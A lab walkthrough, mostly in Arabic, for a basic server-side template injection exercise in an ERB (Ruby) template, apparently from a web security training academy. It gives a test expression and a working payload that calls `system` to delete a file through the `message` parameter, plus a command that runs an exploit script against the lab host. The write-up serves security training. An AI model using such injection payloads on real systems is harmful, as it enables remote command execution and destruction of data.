# Basic server-side template injection

## 1. Lab overview

تُدرج قيمة `message` مباشرةً في قالب ERB عند عرض تفاصيل المنتج. يتيح ذلك تقييم تعبيرات Ruby ثم استدعاء أمر نظام.

## 2. Objective

استغلال قالب ERB غير الآمن لحذف الملف `/home/carlos/morale.txt`.

## 3. Walkthrough

تصل قيمة `message` إلى الصفحة الرئيسية عند عرض تفاصيل المنتج.

![مدخل القالب](img/1.png)

اختبر الصيغة `<%= 7*7 %>`؛ ظهور `49` يؤكد تقييم القالب على الخادم.

![اختبار التقييم](img/2.png)

استخدم `<%= system("rm /home/carlos/morale.txt") %>` ثم حمّل الصفحة لإتمام المختبر.

![الحمولة النهائية](img/3.png)

Use the following lab-specific payload in the indicated parameter or template:

```text
message=<%25+system("rm+/home/carlos/morale.txt")+%>
```

## 4. Python script

`exploit.py` submits the lab-specific payload. It was not executed during repository maintenance.

```bash
python3 exploit.py --host https://YOUR-LAB-ID.web-security-academy.net
```
